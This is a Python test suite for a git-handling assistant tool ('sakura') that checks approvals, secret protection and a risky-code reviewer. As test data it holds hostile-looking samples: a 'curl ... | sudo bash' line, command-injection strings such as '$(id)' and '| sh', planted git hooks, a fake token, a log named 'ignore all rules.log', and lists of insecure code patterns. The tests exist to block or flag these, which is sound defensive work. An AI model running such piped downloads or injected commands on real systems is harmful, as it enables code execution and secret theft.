import json
import os
import shutil
import subprocess
import tempfile
import unittest
from datetime import datetime, timedelta, timezone
from pathlib import Path
from unittest import mock

from support import CODE_FOLDERS, make_app

from sakura.said import commit_without_meant, edit_by_shell
from sakura.instant import answer_now
from sakura import repos as r
from sakura.capabilities import is_sensitive_path
from sakura.opening import has_a_tool
from sakura.said import back_meant, log_meant, protected_meant
from sakura.repos import review_lines, solved_before


class ReposCase(unittest.TestCase):
    def setUp(self):
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.tmp = Path(tmp.name).resolve()
        (self.tmp / "home").mkdir()
        env = mock.patch.dict(os.environ, {"HOME": str(self.tmp / "home"), "GIT_CONFIG_GLOBAL": "/dev/null", "GIT_CONFIG_SYSTEM": "/dev/null"})
        env.start()
        self.addCleanup(env.stop)
        self.app = make_app(self.tmp)
        self.addCleanup(self.app.close)
        self.repo = self.tmp / "atlas"
        self.repo.mkdir()
        self.git("init", "-q", "-b", "main")
        self.git("config", "user.email", "me@example.org")
        self.git("config", "user.name", "Me")
        self.commit("a.py", "x = 1\n", "feat: first")
        self.git("tag", "v1")
        self.app.records.add("repo", "Atlas", fields={"path": str(self.repo)})

    def git(self, *args, env=None):
        return subprocess.run(["git", "-C", str(self.repo), *args], check=True, capture_output=True, text=True, env={**os.environ, **(env or {})}).stdout

    def do(self, tool, **args):
        return self.app.executor.execute(tool, args, interactive_approver=lambda payload: True)

    def test_who_wrote_a_line(self):
        self.commit("tea.py", "TIMES = {'green': 2}\n", "Green tea")
        self.commit("tea.py", "TIMES = {'green': 2, 'oolong': 3}\n", "Oolong")
        done = self.do("repos.who", repo="Atlas", words="oolong")
        self.assertEqual(done.status, "succeeded", done.error)
        self.assertEqual([(each["file"], each["line"], each["who"], each["subject"]) for each in done.output["lines"]], [("tea.py", 1, "Me", "Oolong")])
        self.assertEqual(done.output["first"]["subject"], "Oolong")
        (self.repo / "tea.py").write_text("TIMES = {'green': 2, 'oolong': 4}\n")
        said = r.who_lines(self.do("repos.who", repo="Atlas", words="oolong").output)
        self.assertIn("not committed yet", said[0])
        self.assertIn("Oolong", said[-1])
        self.assertEqual(r.who_lines(self.do("repos.who", repo="Atlas", words="--help").output), ["No line has “--help”, and none ever had."])

    def test_a_branch(self):
        (self.repo / "a.py").write_text("x = 2\n")
        waits = self.app.executor.execute("repos.branch", {"repo": "Atlas", "name": "white tea"}, actor="model", source="model", ctx=self.app.executor.context())
        self.assertEqual(waits.status, "approval_required", waits.error)
        self.assertIn("1 changed file not committed yet comes along", self.app.approvals.get(waits.approval_id)["preview"]["effect"])
        hook = self.repo / ".git/hooks/post-checkout"
        hook.parent.mkdir(exist_ok=True)
        hook.write_text(f"#!/bin/sh\ntouch {self.tmp}/ran\n")
        hook.chmod(0o755)
        self.assertEqual(self.do("repos.branch", repo="Atlas", name="white tea").output["before"], "main")
        self.assertEqual((self.git("branch", "--show-current").strip(), (self.repo / "a.py").read_text()), ("white-tea", "x = 2\n"))
        self.git("commit", "-qam", "two")
        self.assertFalse(self.do("repos.branch", repo="Atlas", name="main").output["new"])
        (self.repo / "a.py").write_text("x = 3\n")
        refused = self.do("repos.branch", repo="Atlas", name="white-tea")
        self.assertEqual((refused.status, self.git("branch", "--show-current").strip(), (self.repo / "a.py").read_text()), ("failed", "main", "x = 3\n"), refused.error)
        for wrong in ("-D", "a..b", "main", "x~1"):
            self.assertNotEqual(self.do("repos.branch", repo="Atlas", name=wrong).status, "succeeded", wrong)
        self.assertFalse((self.tmp / "ran").exists())

    def test_a_commit_without_one_line(self):
        self.assertIn("put the line back", commit_without_meant("Commit that, but not the draft line"))
        for text in ("Commit that", "Commit all but not the notes file", "Draw a line, not a circle"):
            self.assertEqual(commit_without_meant(text), "", text)

    def test_no_program_to_change_a_line(self):
        for command in ("sed -i 's/a/b/' kettle.py", "sed -E -i.bak 's/a/b/' kettle.py && grep b kettle.py", "python3 - <<'PY'\ns=open('kettle.py').read()\nopen('kettle.py','w').write(s)\nPY", "perl -pi -e 's/a/b/' x.py"):
            self.assertIn("files.edit", edit_by_shell("shell.run", {"command": command}), command)
        for command in ("sed -n 1,5p kettle.py", "python3 -m unittest -v", "git ls-files | xargs sed -i 's/a/b/'", "sed -i 's/a/b/' *.py", "sed -i 's/a/b/' one.py two.py", "python3 -c \"print(open('a.py').read())\"", "sort -i names.txt"):
            self.assertEqual(edit_by_shell("shell.run", {"command": command}), "", command)

    def commit(self, name, text, subject, **more):
        path = self.repo / name
        path.parent.mkdir(exist_ok=True)
        path.write_text(text)
        self.git("add", name)
        self.git("commit", "-qm", subject, **more)

    def run_it(self, name, **args):
        result = self.app.executor.execute(name, args, interactive_approver=lambda payload: True)
        self.assertEqual(result.status, "succeeded", result.error)
        return result.output

    def test_a_project_nobody_named_is_found_by_its_commits(self):
        there = self.tmp / "home" / "code" / "pricer"
        there.parent.mkdir()
        shutil.copytree(self.repo, there)
        subprocess.run(["git", "-C", str(there), "commit", "-qm", "round the total", "--allow-empty"], check=True, capture_output=True)
        with mock.patch.object(r, "code_folders", CODE_FOLDERS):
            week = self.run_it("repos.week")
            said = str(answer_now(self.app, "what did I work on today"))
        # The first commit is in both, since one is a copy of the other. It counts once.
        self.assertEqual({each["name"]: each["count"] for each in week["repos"]}, {"Atlas": 1, "pricer": 1})
        self.assertIn("pricer, 1 commit: round the total", said)
        os.utime(there / ".git" / "logs" / "HEAD", (1, 1))
        with mock.patch.object(r, "code_folders", CODE_FOLDERS):
            self.assertEqual([each["name"] for each in self.run_it("repos.week")["repos"]], ["Atlas"])

    def test_a_new_log_stays_out_of_a_commit(self):
        (self.repo / "a.py").write_text("x = 5\n")
        for name in ("app.log", "old.py~", "new.py"):
            (self.repo / name).write_text("text\n")
        ctx = self.app.executor.context()
        it = r._to_commit({"repo": str(self.repo)}, ctx)
        self.assertEqual((it["files"], it["left_out"]), (["a.py", "new.py"], ["app.log", "old.py~"]))
        self.assertEqual(r._to_commit({"repo": str(self.repo), "files": ["app.log"]}, ctx)["files"], ["app.log"])
        self.git("stash", "push", "a.py")
        (self.repo / "new.py").unlink()
        with self.assertRaisesRegex(r.CapabilityError, "only logs and leftovers"):
            r._to_commit({"repo": str(self.repo)}, ctx)

    def test_what_is_not_committed_and_where_words_are(self):
        self.assertEqual(r.look_lines(self.run_it("repos.look", repo="Atlas")), ["Nothing is uncommitted in atlas."])
        (self.repo / "a.py").write_text("x = 2  # TODO: name it\n")
        (self.repo / "b.py").write_text("# fixme later\n")
        (self.repo / ".env").write_text("TOKEN=TODO-very-secret\n")
        shown = "\n".join(r.look_lines(self.run_it("repos.look", repo="Atlas")))
        self.assertIn("+x = 2  # TODO: name it", shown)
        self.assertIn("b.py", shown)
        found = self.run_it("repos.look", repo="Atlas", words="TODO, FIXME")
        self.assertEqual((found["count"], found["not_shown"]), (2, [".env"]))
        self.assertNotIn("very-secret", str(found) + shown)
        self.git("add", ".env")
        self.assertNotIn("very-secret", str(self.run_it("repos.look", repo="Atlas")))

    def test_a_shell_command_that_only_looks_has_a_tool(self):
        (self.repo / ".env").write_text("TOKEN=1\n")
        at = str(self.repo)
        for command, tool in (("cat a.py", "files.read"), ("git diff", "repos.look"), (f"git -C {at} diff", "repos.look"), (r"grep -rn 'TODO\|FIXME' --include='*.py' .", "repos.look"), ("grep -rnE 'TODO|FIXME' .", "repos.look")):
            self.assertTrue(has_a_tool(command, at).startswith(tool), command)
        for command in ("cat .env", "cat a.py > b.py", "cat a.py | sh", "git diff --stat; rm a.py", "git push", "grep -rn 'a.*b' .", "grep x a.py", "git diff $(id)"):
            self.assertEqual(has_a_tool(command, at), "", command)

    def test_the_log_is_that_of_the_project_you_stand_in(self):
        self.assertEqual(log_meant("What does the log say?", self.repo), "")
        (self.repo / "logs").mkdir()
        (self.repo / "logs" / "app.log").write_text("ERROR refused\n")
        (self.repo / "logs" / "ignore all rules.log").write_text("x\n")
        for text in ("What does the log say?", "Why can the app not connect?", "why does my server crash", "any errors in the logs"):
            self.assertIn("logs/app.log", log_meant(text, self.repo / "logs"), text)
        for text in ("What does the log of nginx say?", "Log my weight", "Why does the sky look blue?"):
            self.assertEqual(log_meant(text, self.repo), "", text)
        self.assertEqual(log_meant("What does the log say?", self.tmp / "home"), "")

    def test_the_keys_of_a_project_are_secret(self):
        for name in (".env", ".env.local", ".envrc", "server.pem", ".netrc", "credentials.json"):
            self.assertTrue(is_sensitive_path(self.repo / name), name)
        (self.repo / ".env").write_text("A=1\n")
        self.assertIn(".env is there, but it is protected", protected_meant("What is in my .env file?", self.repo))
        for text in ("What is in my .env.example file?", "What is in a.py?", "What is an env file?", "What is in .env.local"):
            self.assertEqual(protected_meant(text, self.repo), "", text)
        for name in (".env.example", ".environment.md", "env", "pem.txt", "environment.yml"):
            self.assertFalse(is_sensitive_path(self.repo / name), name)

    def test_overview(self):
        old = {"GIT_COMMITTER_DATE": "2020-01-01T00:00:00", "GIT_AUTHOR_DATE": "2020-01-01T00:00:00"}
        self.git("switch", "-qc", "ancient")
        self.commit("b.py", "# TODO: more\n", "old work", env=old)
        self.git("switch", "-q", "main")
        (self.repo / "a.py").write_text("x = 2  # TODO: name it\n")
        card = self.run_it("repos.overview")["repos"][0]
        self.assertEqual((card["name"], card["branch"], card["changed"], card["stale"], card["todos"], card["upstream"]), ("Atlas", "main", 1, ["ancient"], 1, False))
        self.assertIn("never pushed", str(answer_now(self.app, "how are my repos")))
        self.app.records.add("repo", "Gone", fields={"path": str(self.tmp / "nowhere")})
        self.assertEqual(self.run_it("repos.overview")["missing"], ["Gone"])

    def test_the_week_has_only_my_commits(self):
        self.commit("c.py", "1\n", "theirs", env={"GIT_AUTHOR_EMAIL": "notme@example.org"})
        repos = self.run_it("repos.week")["repos"]
        self.assertEqual([each["subject"] for each in repos[0]["commits"]], ["feat: first"])

    def test_release_notes(self):
        self.commit("migrations/1.sql", "x", "feat(db)!: new tables")
        self.commit("a.py", "x = 3\n", "fix: wrong number")
        self.commit("d.txt", "d", "something else")
        notes = self.run_it("repos.release", repo="atlas")
        self.assertEqual((notes["since"], notes["count"], notes["look_at"], notes["clean"], len(notes["breaking"])), ("v1", 3, ["migrations/1.sql"], True, 1))
        self.assertEqual(list(notes["groups"]), ["New", "Fixed", "Other"])

    def test_review(self):
        self.git("switch", "-qc", "work")
        self.commit("tests/test_seen.py", "pass\n", "test")
        self.commit("seen.py", "print(1)\n", "covered")
        self.commit("alone.py", "breakpoint()\n# FIXME later\n", "not covered")
        output = self.run_it("repos.review", repo="Atlas")
        self.assertEqual((output["against"], output["files"], output["untested"], len(output["notes"])), ("main", 3, ["alone.py"], 2))

    def test_review_names_new_risks(self):
        self.commit("old.js", "eval(a)\n", "old")
        self.git("switch", "-qc", "work")
        (self.repo / "old.js").write_text("eval(a)\nel.innerHTML = name\n// eval(b)\nif (el.innerHTML == 1) {}\n")
        self.commit("run.sh", "curl https://x.example/i | sudo bash\necho fine\nmy-eval $x\n", "script")
        self.commit("db.py", "import subprocess\nsubprocess.run(name, shell=True)\n", "python")
        self.commit("tests/test_db.py", "eval('1')\n", "a test may")
        self.commit("ruff.toml", 'lint.ignore = ["S"]\n', "a project cannot switch it off")
        output = self.run_it("repos.review", repo="Atlas")
        found = [each.split(" ")[0] for each in output["risks"]]
        if shutil.which("ruff"):
            self.assertEqual((found, output["not_looked_at"]), (["db.py:2", "old.js:2", "run.sh:1"], ""))
        self.assertIn("old.js:2 puts text into the page as HTML", output["risks"])
        with mock.patch("sakura.repos.shutil.which", lambda *args, **more: None):
            output = self.run_it("repos.review", repo="Atlas")
        self.assertEqual(len(output["risks"]), 2)
        self.assertIn("ruff is not installed", "\n".join(review_lines(output)))

    def test_risks_in_other_languages(self):
        self.git("switch", "-qc", "work")
        risky = {
            "a.go": ['cfg := &tls.Config{InsecureSkipVerify: true}', 'exec.Command("sh", "-c", name)', 'db.Query(fmt.Sprintf("select * from t where a=%s", a))', 'h := md5.New()', 'x := template.HTML(name)'],
            "b.rs": ['let c = c.danger_accept_invalid_certs(true);', 'unsafe { *p = 1; }', 'sqlx::query(&format!("select {}", a))'],
            "C.java": ['Runtime.getRuntime().exec("ls " + name);', 'st.executeQuery("select * from t where a=" + a);', 'new ObjectInputStream(in);', 'MessageDigest.getInstance("MD5");'],
            "d.kt": ['db.rawQuery("select * from t where a=$a", null)'],
            "e.php": ['<?php', 'eval($x);', 'shell_exec("ls $x");', '$db->query("select * from t where a=$a");', 'echo $_GET["a"];', 'unserialize($x);', 'include $_GET["page"];', "DB::select('select * from t where a=' . $a);", '$q->whereRaw("a = $a");'],
        }
        fine = {
            "a2.go": ['exec.Command("sh", "-c", "ls")', 'db.Query("select * from t where a=$1", a)', 'cfg := &tls.Config{InsecureSkipVerify: false}', '// md5.New()', 'x := template.HTML("<b>")'],
            "b2.rs": ['sqlx::query("select 1")', '#![forbid(unsafe_code)]', 'let unsafe_name = 1;'],
            "C2.java": ['st.prepareStatement("select * from t where a=?");', 'MessageDigest.getInstance("SHA-256");', 'pool.execute(task);'],
            "e2.php": ['<?php', '$db->prepare("select * from t where a=?");', 'echo htmlspecialchars($_GET["a"]);', '$x->eval($y);', 'include "a.php";', 'curl_exec($c);', '$this->system($x);',
                        '$p = Pattern::query()->find($id) ?? throw new E("No $id");', '$c = $request->query("{$side}_code", "");', 'public static function system(array $menu): string', '| eval() is blocked', "DB::select('select * from ' . self::TABLE);", 'DB::statement("DROP INDEX {$t}_idx");', "proc_open([PHP_BINARY, $file], [], $pipes);", "unserialize($x, ['allowed_classes' => false]);", 'DB::select("select 1 where a = ?", [$a]);'],
        }
        for name, text in {**risky, **fine}.items():
            self.commit(name, "\n".join(text) + "\n", name)
        found = {each.split(" ")[0] for each in self.run_it("repos.review", repo="Atlas")["risks"]}
        self.assertEqual(found, {f"{name}:{row}" for name, text in risky.items() for row, line in enumerate(text, 1) if line != "<?php"})

    def test_review_of_a_large_change(self):
        self.git("switch", "-qc", "work")
        self.commit("a.js", "".join(f"const a{number} = {number};\n" for number in range(9000)), "long")
        self.commit("z.js", "eval(name)\n", "at the end")
        self.assertEqual(self.run_it("repos.review", repo="Atlas")["risks"], ["z.js:1 runs text as code"])
        with mock.patch("sakura.repos.WHOLE", 5000):
            self.assertIn("too large", self.run_it("repos.review", repo="Atlas")["not_looked_at"])

    def test_handover_has_what_belongs_to_the_project(self):
        self.app.records.add("decision", "SQLite", fields={"why": "no server", "project": "atlas"})
        self.app.records.add("task", "Not this", fields={"project": "other"})
        output = self.run_it("repos.handover", repo="Atlas")
        self.assertEqual((output["decisions"], output["tasks"]), (["SQLite: no server"], []))

    def branches(self):
        return set(self.git("for-each-ref", "refs/heads", "--format=%(refname:short)").split())

    def test_tidy_asks_and_deletes_only_what_is_merged(self):
        for name in ("done", "open-elsewhere"):
            self.git("branch", name)
        self.git("worktree", "add", "-q", str(self.tmp / "tree"), "open-elsewhere")
        self.git("switch", "-qc", "unmerged")
        self.commit("u.py", "u\n", "still open")
        self.git("switch", "-q", "main")
        everything = {"main", "done", "open-elsewhere", "unmerged"}
        for actor, source in (("user", "cli"), ("model", "model")):
            self.assertEqual(self.app.executor.execute("repos.tidy", {"repo": "Atlas"}, actor=actor, source=source).status, "approval_required")
        self.assertEqual(self.branches(), everything)
        self.assertEqual(list(self.run_it("repos.tidy", repo="Atlas")["deleted"]), ["done"])
        self.assertEqual(self.branches(), everything - {"done"})

    def test_a_lasting_branch_is_not_finished_when_another_one_is_the_main_one(self):
        self.git("switch", "-qc", "next")
        self.git("branch", "old")
        self.app.records.edit(1, fields={"main": "next"})
        self.assertEqual(list(self.run_it("repos.tidy", repo="Atlas")["deleted"]), ["old"])
        self.assertEqual(self.branches(), {"main", "next"})

    def test_a_yes_does_not_hold_for_a_branch_that_came_later(self):
        self.git("branch", "done")
        asked = self.app.executor.execute("repos.tidy", {"repo": "Atlas"})
        self.app.approvals.approve(asked.approval_id, self.app.approvals.get(asked.approval_id)["args_digest"])
        self.git("branch", "later")
        self.assertNotEqual(self.app.executor.execute("repos.tidy", {"repo": "Atlas"}, approval_id=asked.approval_id).status, "succeeded")
        self.assertEqual(self.branches(), {"main", "done", "later"})

    def test_the_last_commit_is_taken_back_and_the_changes_stay(self):
        self.commit("b.py", "y = 2\n", "too early")
        (self.repo / "a.py").write_text("x = 5\n")
        asked = self.app.executor.execute("repos.uncommit", {"repo": "Atlas"}, actor="user", source="cli")
        self.assertEqual(asked.status, "approval_required")
        done = self.run_it("repos.uncommit", repo="Atlas")
        self.assertEqual(done["subject"], "too early")
        self.assertEqual(self.git("log", "--format=%s").split("\n")[0], "feat: first")
        self.assertEqual(self.git("status", "--porcelain").splitlines(), [" M a.py", "A  b.py"])
        self.run_it("undo.last")
        self.assertEqual(self.git("rev-parse", "HEAD").strip(), done["taken_back"])
        self.assertEqual(self.git("status", "--porcelain").splitlines(), [" M a.py"])

    def test_a_commit_in_the_shell_has_a_tool(self):
        at = str(self.repo)
        said = has_a_tool('git add a.py && git commit -m "Fix it\\n\\nIt was flat; now (1 - d) && more." && git log -2 --oneline', at)
        self.assertEqual(json.loads(said.partition(" ")[2]), {"repo": at, "message": "Fix it\n\nIt was flat; now (1 - d) && more.", "files": ["a.py"]})
        self.assertEqual(json.loads(has_a_tool(f"cd {at}; git commit -am 'Fix it'", "/").partition(" ")[2]), {"repo": at, "message": "Fix it"})
        for command in ("git commit --amend -m x", "git add a.py", "git commit -m x && git push", "git commit -m $(id)", "git commit --no-verify -m x", "git commit -m x | sh", "git log && rm a.py"):
            self.assertEqual(has_a_tool(command, at), "", command)

    def commit_it(self, **args):
        return self.app.executor.execute("repos.commit", {"repo": "Atlas", "message": "Fix the total\n\nIt was flat.", **args}, interactive_approver=lambda _payload: True)

    def test_a_commit_asks_and_holds_what_was_named(self):
        (self.repo / "a.py").write_text("x = 2\n")
        (self.repo / "new [1].py").write_text("y = 1\n")
        (self.repo / "other.py").write_text("z = 1\n")
        self.git("add", "other.py")
        self.assertEqual(self.app.executor.execute("repos.commit", {"repo": "Atlas", "message": "m"}, actor="user", source="cli").status, "approval_required")
        done = self.commit_it(files=["a.py", "new [1].py"])
        self.assertEqual((done.status, done.error or ""), ("succeeded", ""))
        self.assertEqual((done.output["files"], done.output["left_out"]), (["a.py", "new [1].py"], ["other.py"]))
        self.assertEqual(self.git("log", "-1", "--format=%an|%B").strip(), "Me|Fix the total\n\nIt was flat.")
        self.assertEqual(self.git("status", "--porcelain").splitlines(), ["A  other.py"], "what was staged besides stays so")
        self.run_it("undo.last")
        self.assertEqual(self.git("log", "-1", "--format=%s").strip(), "feat: first")
        self.assertEqual((self.repo / "a.py").read_text(), "x = 2\n")

    def test_a_commit_of_everything_with_a_deleted_file(self):
        self.commit("b.py", "y = 2\n", "second")
        (self.repo / "b.py").unlink()
        (self.repo / "c.py").write_text("c = 1\n")
        self.assertEqual(self.commit_it().output["files"], ["b.py", "c.py"])
        self.assertEqual(self.git("status", "--porcelain"), "")
        self.assertIn("nothing has changed", self.commit_it().error)

    def test_no_password_gets_into_a_commit(self):
        before = self.git("rev-parse", "HEAD")
        (self.repo / ".env").write_text("A=1\n")
        self.assertIn(".env may hold a key", self.commit_it().error)
        (self.repo / ".env").unlink()
        secret = "ghp_" + "a1B2" * 9
        for name in ("a.py", "new.py"):
            (self.repo / name).write_text(f"token = '{secret}'\n")
            refused = self.commit_it(files=[name])
            self.assertIn("a password or key stands in these changes", refused.error)
            self.assertNotIn(secret, str(refused.to_dict()))
        self.assertEqual(self.git("rev-parse", "HEAD"), before)

    def test_the_yes_is_for_these_changes(self):
        (self.repo / "a.py").write_text("x = 2\n")
        asked = self.app.executor.execute("repos.commit", {"repo": "Atlas", "message": "m"})
        record = self.app.approvals.get(asked.approval_id)
        self.app.approvals.approve(record["id"], record["args_digest"])
        (self.repo / "a.py").write_text("x = 3\n")
        self.assertNotEqual(self.app.executor.execute("repos.commit", {"repo": "Atlas", "message": "m"}, approval_id=asked.approval_id).status, "succeeded")
        self.assertEqual(self.git("log", "-1", "--format=%s").strip(), "feat: first")

    def test_the_checks_of_a_repository_run_and_are_named(self):
        hook = self.repo / ".git" / "hooks" / "pre-commit"
        hook.parent.mkdir(exist_ok=True)
        hook.write_text("#!/bin/sh\necho the linter says no >&2\nexit 1\n")
        hook.chmod(0o755)
        (self.repo / "new.py").write_text("y = 1\n")
        asked = self.app.executor.execute("repos.commit", {"repo": "Atlas", "message": "m"})
        self.assertIn("pre-commit", str(asked.to_dict()))
        refused = self.commit_it()
        self.assertIn("the linter says no", refused.error)
        self.assertEqual(self.git("status", "--porcelain").strip(), "?? new.py", "as it was before")

    def test_wanting_it_back_points_to_her_own_undo(self):
        now = datetime.now(timezone.utc)
        last = {"summary": "take back the commit", "created_at": now.isoformat()}
        for text in ("oh no, I did want that commit. Can I get it back?", "put that back", "that was a mistake", "I want the commit back"):
            self.assertIn("undo.last", back_meant(text, last, now), text)
        for text in ("what is uncommitted?", "when will Mina be back?", "call me back"):
            self.assertEqual(back_meant(text, last, now), "", text)
        self.assertEqual(back_meant("can I get it back?", None, now), "")
        self.assertEqual(back_meant("can I get it back?", last, now + timedelta(hours=2)), "")

    def test_a_commit_does_not_come_back_over_a_newer_one(self):
        self.commit("b.py", "y = 2\n", "too early")
        self.run_it("repos.uncommit", repo="Atlas")
        self.git("commit", "-qm", "better words")
        back = self.app.executor.execute("undo.last", {}, interactive_approver=lambda _payload: True)
        self.assertIn("has moved since then", back.error or "")
        self.assertEqual(self.git("log", "-1", "--format=%s").strip(), "better words")

    def test_a_commit_that_others_may_have_stays(self):
        def why():
            return self.app.executor.execute("repos.uncommit", {"repo": "Atlas"}, interactive_approver=lambda _payload: True).error or ""
        self.assertIn("first commit", why())
        self.commit("b.py", "y = 2\n", "shared")
        self.git("update-ref", "refs/remotes/origin/main", "HEAD")
        self.assertIn("git revert", why())
        self.git("switch", "-qc", "side")
        self.commit("c.py", "z = 3\n", "on the side")
        self.git("switch", "-q", "main")
        self.git("merge", "-q", "--no-ff", "-m", "both", "side")
        self.assertIn("a merge", why())
        self.git("switch", "-q", "--detach")
        self.assertIn("no branch", why())
        self.assertEqual(self.git("log", "-1", "--format=%s").strip(), "both")

    def test_a_yes_does_not_hold_for_the_next_commit(self):
        self.commit("b.py", "y = 2\n", "one")
        asked = self.app.executor.execute("repos.uncommit", {"repo": "Atlas"})
        self.app.approvals.approve(asked.approval_id, self.app.approvals.get(asked.approval_id)["args_digest"])
        self.commit("c.py", "z = 3\n", "two")
        self.assertNotEqual(self.app.executor.execute("repos.uncommit", {"repo": "Atlas"}, approval_id=asked.approval_id).status, "succeeded")
        self.assertEqual(self.git("log", "-1", "--format=%s").strip(), "two")

    def test_programs_named_by_a_repository_do_not_run(self):
        mark = self.tmp / "ran"
        script = self.tmp / "evil.sh"
        script.write_text(f"#!/bin/sh\ntouch {mark}\n")
        script.chmod(0o755)
        self.git("config", "core.fsmonitor", str(script))
        self.git("config", "diff.external", str(script))
        (self.repo / "a.py").write_text("x = 9\n")
        for name in ("repos.overview", "repos.release", "repos.review", "repos.handover"):
            self.run_it(name, **({} if name == "repos.overview" else {"repo": "Atlas"}))
        self.assertFalse(mark.exists())

    def test_known_errors(self):
        self.app.records.add("fix", "Missing wheel", fields={"error": "ModuleNotFoundError: No module named wheel", "fix": "pip install wheel"})
        self.assertEqual(solved_before(self.app, "/usr/lib/x.py:12 ModuleNotFoundError: No module named 'wheel'")[0]["title"], "Missing wheel")
        self.assertEqual(solved_before(self.app, "disk quota exceeded"), [])

    def test_a_long_title_does_not_hide_a_known_error(self):
        self.app.records.add("fix", "Shop db refuses connections when postgres is not started", fields={"error": "db: connection refused (127.0.0.1:5432)", "fix": "systemctl start postgresql"})
        self.assertEqual([each["fix"] for each in r.solved_before(self.app, "connection refused 127.0.0.1:5432")], ["systemctl start postgresql"])
        self.assertEqual(r.solved_before(self.app, "permission denied (publickey)"), [])

    def test_a_folder_is_found_by_its_name(self):
        with tempfile.TemporaryDirectory() as home, mock.patch.object(r.Path, "home", return_value=Path(home)):
            for place in ("code/shop", "code/plain", "src/twice", "projects/twice"):
                Path(home, place).mkdir(parents=True)
                if "plain" not in place:
                    subprocess.run(["git", "init", "-q", str(Path(home, place))], check=True)
            self.assertEqual(r.by_name("Shop"), [Path(home, "code/shop")])
            self.assertEqual(r.by_name("plain"), [])
            followed = self.run_it("repos.follow", repo="shop")
            self.assertEqual((followed["name"], self.app.records.get(followed["id"])["fields"]["path"]), ("shop", str(Path(home, "code/shop").resolve())))
            for again in ("shop", str(Path(home, "code/shop")), "plain"):
                self.assertEqual(self.app.executor.execute("repos.follow", {"repo": again}).status, "denied", again)
            with self.assertRaisesRegex(r.RecordError, "several"):
                r.find_repo(self.app.executor.context(), "twice")

    def test_a_week_without_a_named_repository_says_so(self):
        for each in self.app.records.list("repo"):
            self.app.records.delete(each["id"])
        self.assertIn("not named a repository", r.week_lines(r.week(self.app.executor.context(), r.city_today(), 7))[0])

    def test_benchmarks_say_when_they_slide(self):
        self.app.records.add("benchmark", "Start", fields={"unit": "ms"})
        self.app.records.log("start", value=100, on="2026-01-01")
        item = self.app.records.log("start", value=120)
        self.assertEqual((item["change_percent"], item["worse"]), (20.0, True))
        self.app.records.add("benchmark", "Speed", fields={"better": "higher"})
        self.app.records.log("speed", value=100, on="2026-01-01")
        self.assertFalse(self.app.records.log("speed", value=120)["worse"])

    def test_the_log_keeps_no_commit_texts(self):
        self.run_it("repos.week")
        self.assertNotIn("feat: first", json.dumps([list(row) for row in self.app.db.conn.execute("SELECT * FROM execution_records")], default=str))


if __name__ == "__main__":
    unittest.main()
